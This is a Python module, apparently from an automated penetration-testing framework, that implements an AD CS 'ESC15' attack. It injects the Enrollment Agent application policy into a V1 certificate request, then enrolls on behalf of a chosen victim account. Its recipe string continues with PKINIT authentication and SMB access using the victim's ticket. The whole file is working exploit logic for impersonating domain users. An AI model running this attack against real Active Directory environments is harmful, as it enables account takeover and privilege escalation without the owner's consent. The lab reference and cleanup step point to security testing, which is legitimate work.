"""ADCS-ESC15: inject Enrollment Agent application policy into a V1 request.

The target template must be a V1, enrollee-supplies-subject template lacking
Enrollment Agent in its own EKU. This executor requests the agent policy in
the CSR, then uses that certificate to enroll on behalf of the victim. It
requires PKINIT and ticket-backed access before proof.
"""
from __future__ import annotations

from pathlib import Path

from cryptography.hazmat.primitives.serialization import pkcs12
from cryptography.x509 import ExtensionNotFound, ObjectIdentifier

from .. import netresolve
from ..recommend import ParamSpec
from ._adcs_request_common import ADCSRequestExecutor


ENROLLMENT_AGENT_OID = "1.3.6.1.4.1.311.20.2.1"
_APP_POLICIES_EXTENSION = ObjectIdentifier("1.3.6.1.4.1.311.21.10")
_AGENT_OID_DER = bytes.fromhex("2b060104018237140201")


class ADCSESC15Executor(ADCSRequestExecutor):
    technique = "ADCS-ESC15"
    retention_supported = True
    verified_recipe = True
    template_default = "WebServer"
    template_description = ("V1 server-auth template with enrollee-supplied subject "
                            "and no native Enrollment Agent EKU.")
    recipe_ref = ("GOAD-verified ADCS-ESC15: certipy-ad req -template <V1> "
                  "-application-policies Enrollment-Agent-OID -> "
                  "req -on-behalf-of <victim> -pfx <agent-pfx> "
                  "-> auth (PKINIT) -> nxc smb --use-kcache; "
                  "destroy both issued PFXs and the cache")

    def param_specs(self, ctx, finding):
        return super().param_specs(ctx, finding) + [ParamSpec(
            name="on_behalf_template", kind="free",
            description="Authentication template accepting Enrollment Agent requests.",
            recommended=(finding.entity or {}).get("on_behalf_template") or "User",
            rationale="User is the conventional agent-enrollable authentication template; "
                      "override for the CA's restrictions.")]

    def _requests(self, cfg, v):
        victim = v["impersonate"]
        if "\\" not in victim:
            account, _, realm = victim.partition("@")
            requested_realm = (netresolve.netbios(cfg) if not realm or
                               realm.lower() == cfg.domain.lower() else realm)
            victim = f"{requested_realm}\\{account}"
        return [
            ("agent_request", v["template"],
             ["-application-policies", ENROLLMENT_AGENT_OID], cfg.username or "cert"),
            ("cert_request", v["on_behalf_template"],
             ["-on-behalf-of", victim, "-pfx", "<enrollment-agent-pfx>"],
             v["impersonate"]),
        ]

    def _certificate_check(self, name, pfx):
        if name != "agent_request":
            return None
        try:
            _, cert, _ = pkcs12.load_key_and_certificates(Path(pfx).read_bytes(), None)
            extension = cert.extensions.get_extension_for_oid(_APP_POLICIES_EXTENSION)
            # Certipy's Microsoft Application Policies extension is opaque to
            # cryptography; require the exact DER-encoded agent OID in its value.
            ok = _AGENT_OID_DER in extension.value.value
        except (AttributeError, ExtensionNotFound, OSError, TypeError, ValueError):
            ok = False
        return "agent_policy_check", ok
